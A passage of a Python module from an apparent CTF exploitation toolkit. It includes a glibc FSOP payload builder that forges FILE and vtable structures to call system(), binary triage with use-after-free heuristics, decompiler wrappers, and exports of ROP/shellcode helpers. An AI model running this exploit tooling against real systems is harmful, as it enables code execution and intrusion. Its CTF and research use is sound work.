            "_IO_UNBUFFERED (0x2) is set; _IO_wdoallocbuf may skip the fake "
            "__doallocate call. Change the command prefix."
        )
    file_blob = bytearray(0x100)
    file_blob[0x00:0x04] = flags_bytes
    file_blob[0x20:0x28] = p64(write_base)
    file_blob[0x28:0x30] = p64(write_ptr)
    file_blob[0x68:0x70] = p64(chain)
    file_blob[0x70:0x78] = p64(1)
    file_blob[0x88:0x90] = p64(lock_addr)
    file_blob[0xA0:0xA8] = p64(wide)
    file_blob[0xC0:0xC4] = p32(mode)
    file_blob[0xD8:0xE0] = p64(wfile_jumps)
    wide_blob = bytearray(0x100)
    wide_blob[0x18:0x20] = p64(0)
    wide_blob[0x20:0x28] = p64(1)
    wide_blob[0xE0:0xE8] = p64(vt)
    vt_blob = bytearray(0x70)
    vt_blob[0x68:0x70] = p64(system)
    blob = bytes(file_blob) + bytes(wide_blob) + bytes(vt_blob)
    writes = [{"address": file_addr, "data_hex": blob.hex(), "length": len(blob)}]
    if list_all and fake_file:
        writes.append(
            {"address": int(list_all), "data_hex": p64(int(fake_file)).hex(), "length": 8}
        )
    return {
        "ok": True,
        "blob_hex": blob.hex(),
        "length": len(blob),
        "file_address": file_addr,
        "wide_data": wide,
        "vtable": vt,
        "lock": lock_addr,
        "flags": flags,
        "flags_bytes": flags_bytes.hex(),
        "command": raw_command.decode("latin-1", "replace"),
        "writes": writes,
        "notes": notes,
        "struct_offsets": {
            "file_write_base": 0x20,
            "file_write_ptr": 0x28,
            "file_chain": 0x68,
            "file_lock": 0x88,
            "file_wide_data": 0xA0,
            "file_mode": 0xC0,
            "file_vtable": 0xD8,
            "wide_write_base": 0x18,
            "wide_vtable": 0xE0,
            "jump_doallocate": 0x68,
        },
    }


# --------------------------------------------------------------------------- #
# static triage and decompilation
# --------------------------------------------------------------------------- #


def run_command(
    args: list[str] | str,
    *,
    timeout: float = 60.0,
    cwd: str | Path | None = None,
    max_output: int = 2_000_000,
) -> dict[str, Any]:
    shell = isinstance(args, str)
    if not shell and isinstance(args, list) and args and Path(str(args[0])).name in SANDBOXED_ANALYZERS:
        result = run_analyzer_command(
            [str(item) for item in args],
            timeout=timeout,
            text=True,
            cwd=Path(cwd) if cwd else None,
        )
        stdout = str(result.get("stdout") or "")[:max_output]
        stderr = str(result.get("stderr") or "")[:max_output]
        return {
            "ok": result["returncode"] == 0,
            "returncode": int(result["returncode"]),
            "stdout": stdout,
            "stderr": stderr,
            "mode": result.get("mode", ""),
            "sandboxed": bool(result.get("sandboxed")),
        }
    try:
        proc = subprocess.run(
            args,
            shell=shell,
            cwd=str(cwd) if cwd else None,
            capture_output=True,
            timeout=timeout,
            check=False,
        )
        stdout = proc.stdout[:max_output].decode("utf-8", "replace")
        stderr = proc.stderr[:max_output].decode("utf-8", "replace")
        return {
            "ok": proc.returncode == 0,
            "returncode": proc.returncode,
            "stdout": stdout,
            "stderr": stderr,
            "mode": "host",
            "sandboxed": False,
        }
    except (OSError, subprocess.SubprocessError) as exc:
        return {
            "ok": False,
            "returncode": -1,
            "stdout": "",
            "stderr": str(exc),
            "mode": "host",
            "sandboxed": False,
        }


def _elf_protections(path: Path, readelf: str) -> dict[str, Any]:
    info: dict[str, Any] = {
        "pie": False,
        "nx": False,
        "canary": False,
        "relro": "none",
        "fortify": False,
    }
    if not readelf:
        return info
    header = run_command([readelf, "-hW", str(path)], timeout=30)
    if "Type:" in header["stdout"]:
        info["pie"] = "DYN" in header["stdout"] and "PIE" not in header["stdout"].upper()
    program = run_command([readelf, "-lW", str(path)], timeout=30)
    if "GNU_STACK" in program["stdout"]:
        for line in program["stdout"].splitlines():
            if "GNU_STACK" in line:
                info["nx"] = "RWE" not in line and "E" not in line.split()[-1]
                break
    if "GNU_RELRO" in program["stdout"]:
        info["relro"] = "partial"
        dynamic = run_command([readelf, "-dW", str(path)], timeout=30)
        if "BIND_NOW" in dynamic["stdout"]:
            info["relro"] = "full"
    symbols = run_command([readelf, "-sW", str(path)], timeout=60, max_output=4_000_000)
    if "__stack_chk_fail" in symbols["stdout"]:
        info["canary"] = True
    if "__fortify_fail" in symbols["stdout"] or "__memcpy_chk" in symbols["stdout"]:
        info["fortify"] = True
    return info


def triage_binary(path: str | Path, output_dir: str | Path) -> dict[str, Any]:
    path = Path(path).resolve()
    output = Path(output_dir).resolve()
    output.mkdir(parents=True, exist_ok=True)
    if not path.is_file():
        raise PwnError(f"binary not found: {path}")
    file_cmd = shutil.which("file")
    readelf = shutil.which("readelf")
    objdump = shutil.which("objdump")
    rizin = shutil.which("rizin") or shutil.which("radare2")
    strings = shutil.which("strings")
    checksec = shutil.which("checksec")

    report: dict[str, Any] = {
        "path": str(path),
        "size": path.stat().st_size,
        "sha256": hashlib.sha256(path.read_bytes()).hexdigest(),
        "protections": _elf_protections(path, readelf or ""),
        "file": "",
        "checksec": "",
        "strings": [],
        "functions": [],
        "free_contexts": [],
        "malloc_contexts": [],
        "jump_tables": [],
        "menu_strings": [],
        "uaf_hints": [],
        "disassembly_path": "",
        "report_path": "",
    }
    if file_cmd:
        report["file"] = run_command([file_cmd, "-b", "--", str(path)], timeout=20)["stdout"].strip()
    if checksec:
        report["checksec"] = run_command([checksec, "--file=" + str(path)], timeout=30)["stdout"].strip()
    if strings:
        out = run_command([strings, "-a", "-n", "5", str(path)], timeout=60, max_output=1_000_000)["stdout"]
        report["strings"] = out.splitlines()[:500]
        report["menu_strings"] = [
            line for line in out.splitlines()
            if re.search(r"(^|\s)\d\)\s|menu|choice|option|crest|gauge|recede|reverse|splice|free|edit|delete|show", line, re.I)
        ][:100]

    disasm = ""
    if rizin:
        afl = run_command([rizin, "-A", "-q", "-c", "aflj", str(path)], timeout=120, max_output=2_000_000)
        if afl["stdout"].strip().startswith("["):
            try:
                report["functions"] = json.loads(afl["stdout"])
            except json.JSONDecodeError:
                report["functions"] = []
        if not report["functions"]:
            afl_text = run_command([rizin, "-A", "-q", "-c", "afl", str(path)], timeout=120)
            report["functions"] = {"text": afl_text["stdout"]}
        pdc = run_command([rizin, "-A", "-q", "-c", "pdc @@f", str(path)], timeout=180, max_output=4_000_000)
        disasm = pdc["stdout"] or ""
    if not disasm and objdump:
        disasm = run_command(
            [objdump, "-d", "-M", "intel", "--no-show-raw-insn", str(path)],
            timeout=180,
            max_output=4_000_000,
        )["stdout"]
    if disasm:
        disasm_path = output / "disasm.asm"
        disasm_path.write_text(disasm, encoding="utf-8", errors="replace")
        report["disassembly_path"] = str(disasm_path)
        lines = disasm.splitlines()
        for index, line in enumerate(lines):
            lower = line.lower()
            is_free = (
                "<free@plt>:" not in lower
                and bool(re.search(r"\b(?:call|jmp)\b[^\n]*(?:<free@plt>|free@plt)", lower))
            )
            if is_free:
                context = "\n".join(lines[max(0, index - 12): index + 10])
                report["free_contexts"].append(context)
                prior = "\n".join(lines[max(0, index - 10): index])
                field = re.search(
                    r"mov\s+rdi,\s*(?:qword ptr )?\[(r[a-z0-9]+)\+0x([0-9a-f]+)\]",
                    prior,
                    re.I,
                )
                if field:
                    reg, off = field.group(1).lower(), field.group(2).lower()
                    after = "\n".join(lines[index + 1: index + 80])
                    reused = bool(re.search(rf"\[{reg}\+0x{off}\]", after, re.I))
                    cleared = bool(
                        re.search(
                            rf"mov\s+(?:qword ptr )?\[{reg}\+0x{off}\],\s*0",
                            "\n".join(lines[index + 1: index + 20]),
                            re.I,
                        )
                    )
                    hint = (
                        f"free() takes [{reg}+0x{off}]; "
                        f"later reuse in the same function={reused}, cleared={cleared}."
                    )
                    if reused and not cleared:
                        hint += " This is a strong free-without-null/UAF candidate."
                    report["uaf_hints"].append(hint)
                else:
                    report["uaf_hints"].append(
                        "free() argument is not a direct struct field; inspect the context "
                        "for a pointer retained after the free."
                    )
            is_malloc = (
                "<malloc@plt>:" not in lower
                and bool(re.search(r"\b(?:call|jmp)\b[^\n]*(?:<malloc@plt>|malloc@plt)", lower))
            )
            if is_malloc:
                report["malloc_contexts"].append("\n".join(lines[max(0, index - 8): index + 6]))
            if re.search(r"\bcall\b\s+(?:qword ptr )?\[[^\]]*\*8[^\]]*\]", lower):
                report["jump_tables"].append(line.strip())
        # Deduplicate noisy context lists.
        report["free_contexts"] = list(dict.fromkeys(report["free_contexts"]))[:60]
        report["malloc_contexts"] = list(dict.fromkeys(report["malloc_contexts"]))[:60]
        report["uaf_hints"] = list(dict.fromkeys(report["uaf_hints"]))[:40]
        report["jump_tables"] = list(dict.fromkeys(report["jump_tables"]))[:40]

    report_path = output / "triage.json"
    report_path.write_text(json.dumps(report, indent=2, ensure_ascii=False), encoding="utf-8")
    report["report_path"] = str(report_path)
    return report


def decompile_binary(
    path: str | Path,
    output_dir: str | Path,
    function: str = "",
    engine: str = "auto",
    timeout: float = 240.0,
) -> dict[str, Any]:
    """Decompile with Ghidra headless, then rizin, then objdump.

    ``engine`` may be ``auto``, ``ghidra``, ``rizin``, or ``objdump``.
    """
    path = Path(path).resolve()
    output = Path(output_dir).resolve()
    output.mkdir(parents=True, exist_ok=True)
    target = output / "decompiled.c"
    engine = (engine or "auto").strip().lower()
    notes: list[str] = []

    analyze = shutil.which("analyzeHeadless")
    if not analyze:
        candidate = Path("/root/ghidra/support/analyzeHeadless")
        if candidate.is_file():
            analyze = str(candidate)
    script_dir = Path(__file__).resolve().parents[2] / "scripts" / "ghidra"
    if engine in {"auto", "ghidra"} and analyze and script_dir.is_dir():
        project_dir = output / "ghidra_projects"
        project_dir.mkdir(parents=True, exist_ok=True)
        project_name = (
            f"ctf_{hashlib.sha256(str(path).encode()).hexdigest()[:10]}_{int(time.time())}"
        )
        try:
            if target.exists():
                target.unlink()
        except OSError:
            pass
        command = [
            analyze,
            str(project_dir),
            project_name,
            "-import",
            str(path),
            "-analysisTimeoutPerFile",
            "300",
            "-scriptPath",
            str(script_dir),
            "-postScript",
            "DecompileAll.java",
            str(target),
            "-deleteProject",
        ]
        result = run_command(command, timeout=max(60.0, float(timeout) * 1.5), max_output=2_000_000)
        if (
            target.is_file()
            and target.stat().st_size > 0
            and "DecompileAll: wrote" in result["stdout"]
        ):
            return {
                "ok": True,
                "path": str(target),
                "engine": "ghidra-headless",
                "chars": target.stat().st_size,
                "stdout": result["stdout"][-2000:],
                "stderr": result["stderr"][-4000:],
                "notes": notes,
            }
        notes.append(f"Ghidra headless failed: {result['stderr'][-500:] or result['stdout'][-500:]}")
        if engine == "ghidra":
            raise PwnError(notes[-1])

    rizin = shutil.which("rizin") or shutil.which("radare2")
    if engine in {"auto", "rizin"} and rizin:
        command = (
            [rizin, "-A", "-q", "-c", f"pdc @ {function}", str(path)]
            if function
            else [rizin, "-A", "-q", "-c", "pdc @@f", str(path)]
        )
        result = run_command(command, timeout=float(timeout), max_output=8_000_000)
        if result["stdout"].strip() and "does not exist" not in result["stderr"]:
            target.write_text(result["stdout"], encoding="utf-8", errors="replace")
            return {
                "ok": True,
                "path": str(target),
                "engine": "rizin-pdc",
                "chars": len(result["stdout"]),
                "stderr": result["stderr"][:4000],
                "notes": notes,
            }
        notes.append("rizin pdc unavailable; using rizin pdf disassembly")
        command = (
            [rizin, "-A", "-q", "-c", f"pdf @ {function}", str(path)]
            if function
            else [rizin, "-A", "-q", "-c", "pdf @@f", str(path)]
        )
        result = run_command(command, timeout=float(timeout), max_output=8_000_000)
        if result["stdout"].strip():
            target.write_text(result["stdout"], encoding="utf-8", errors="replace")
            return {
                "ok": True,
                "path": str(target),
                "engine": "rizin-pdf",
                "chars": len(result["stdout"]),
                "stderr": result["stderr"][:4000],
                "notes": notes,
            }

    objdump = shutil.which("objdump")
    if engine in {"auto", "objdump", "rizin"} and objdump:
        result = run_command(
            [objdump, "-d", "-M", "intel", "--no-show-raw-insn", str(path)],
            timeout=float(timeout),
            max_output=8_000_000,
        )
        target.write_text(result["stdout"], encoding="utf-8", errors="replace")
        return {
            "ok": True,
            "path": str(target),
            "engine": "objdump",
            "chars": len(result["stdout"]),
            "stderr": result["stderr"][:4000],
            "notes": notes,
        }
    raise PwnError("no decompiler available (analyzeHeadless/rizin/objdump)")


# --------------------------------------------------------------------------- #
# toolchain status
# --------------------------------------------------------------------------- #


def toolchain_status() -> dict[str, Any]:
    names = [
        "ncat",
        "nc",
        "socat",
        "gdb",
        "rizin",
        "radare2",
        "objdump",
        "readelf",
        "checksec",
        "patchelf",
        "ROPgadget",
        "one_gadget",
        "ghidraRun",
        "analyzeHeadless",
        "docker",
    ]
    tools: dict[str, str] = {}
    for name in names:
        path = shutil.which(name)
        if not path and name == "analyzeHeadless":
            candidate = Path("/root/ghidra/support/analyzeHeadless")
            path = str(candidate) if candidate.is_file() else None
        tools[name] = path or ""
    python_probe = run_command(
        ["python3", "-c", "import pwn, sys; print(pwn.__version__ if hasattr(pwn,'__version__') else 'pwntools')"],
        timeout=15,
    )
    tools["pwntools"] = python_probe["stdout"].strip() if python_probe["ok"] else ""
    missing = [name for name, path in tools.items() if not path]
    hints = []
    if "ncat" in missing:
        hints.append("apt-get install -y ncat (or use the pwn_session tools, which need no ncat)")
    if "pwntools" in missing:
        hints.append("python3 -m pip install --break-system-packages pwntools (or run exploit code in ctf-hunter-solver)")
    if "rizin" in missing and "radare2" in missing:
        hints.append("install rizin/radare2 for local decompilation; objdump is the fallback")
    return {
        "ok": True,
        "tools": tools,
        "missing": missing,
        "hints": hints,
    }


def matrix_status(matrix_dir: str | Path) -> dict[str, Any]:
    root = Path(matrix_dir).expanduser()
    entries = []
    if root.is_dir():
        for child in sorted(root.iterdir()):
            if not child.is_dir():
                continue
            libc = next(iter(child.glob("libc.so.6")), None) or next(iter(child.glob("**/libc.so.6")), None)
            ld = next(iter(child.glob("ld-linux*.so*")), None) or next(iter(child.glob("**/ld-linux*.so*")), None)
            if not libc or not ld:
                continue
            version = ""
            build_id = ""
            try:
                image = ELFImage.from_file(libc)
                version = image.version_string()
                build_id = image.build_id()
            except Exception:
                probe = run_command([str(libc)], timeout=10)
                if probe["stdout"]:
                    version = probe["stdout"].splitlines()[0]
            entries.append(
                {
                    "label": child.name,
                    "dir": str(child),
                    "libc": str(libc),
                    "ld": str(ld),
                    "version": version,
                    "build_id": build_id,
                }
            )
    return {"ok": True, "matrix_dir": str(root), "count": len(entries), "entries": entries}


# --------------------------------------------------------------------------- #
# exports for pwn_py
# --------------------------------------------------------------------------- #


def pwn_py_namespace(session: PwnSession) -> dict[str, Any]:
    namespace: dict[str, Any] = {
        "s": session,
        "session": session,
        "io": session,
        "p64": p64,
        "p32": p32,
        "p16": p16,
        "u64": u64,
        "u32": u32,
        "u16": u16,
        "flat": flat,
        "safe_link": safe_link,
        "safe_link_decode": safe_link_decode,
        "find_libc_base": find_libc_base,
        "resolve_libc": resolve_remote_libc,
        "resolve_remote_libc": resolve_remote_libc,
        "chunked_reader": chunked_reader,
        "ELFImage": ELFImage,
        "libc_info": libc_info,
        "struct_offsets": struct_offsets,
        "fsop_payload": fsop_payload,
        "bytes": bytes,
        "bytearray": bytearray,
        "hex": hex,
        "len": len,
        "print": print,
    }
    # Optional recon helpers (lazy import avoids a pwn_ops <-> pwn_recon cycle).
    try:
        from . import pwn_recon

        namespace.update(
            {
                "recon": pwn_recon,
                "gadget_scan": pwn_recon.scan_gadgets_from_file,
                "profile_from_file": pwn_recon.profile_from_file,
                "profile_from_reader": pwn_recon.profile_from_reader,
                "decode_seccomp": pwn_recon.decode_seccomp,
                "heap_sim": pwn_recon.heap_sim,
                "build_orw_chain": pwn_recon.build_orw_chain,
                "srop_frame": pwn_recon.srop_frame,
                "parse_crash_report": pwn_recon.parse_crash_report,
                "find_main_return_offset": pwn_recon.find_main_return_offset,
            }
        )
    except Exception:  # noqa: BLE001 - optional helpers
        pass
    # Optional pwntools extras; the server works without them.
    try:
        from pwn import ELF, ROP, SigreturnFrame, asm, context, shellcraft

        namespace.update(
            {
                "pwnlib": __import__("pwnlib"),
                "ELF": ELF,
                "ROP": ROP,
                "SigreturnFrame": SigreturnFrame,
                "context": context,
                "asm": asm,
                "shellcraft": shellcraft,
                "pwntools_available": True,
            }
        )
    except Exception:  # noqa: BLE001
        namespace["pwntools_available"] = False
    return namespace
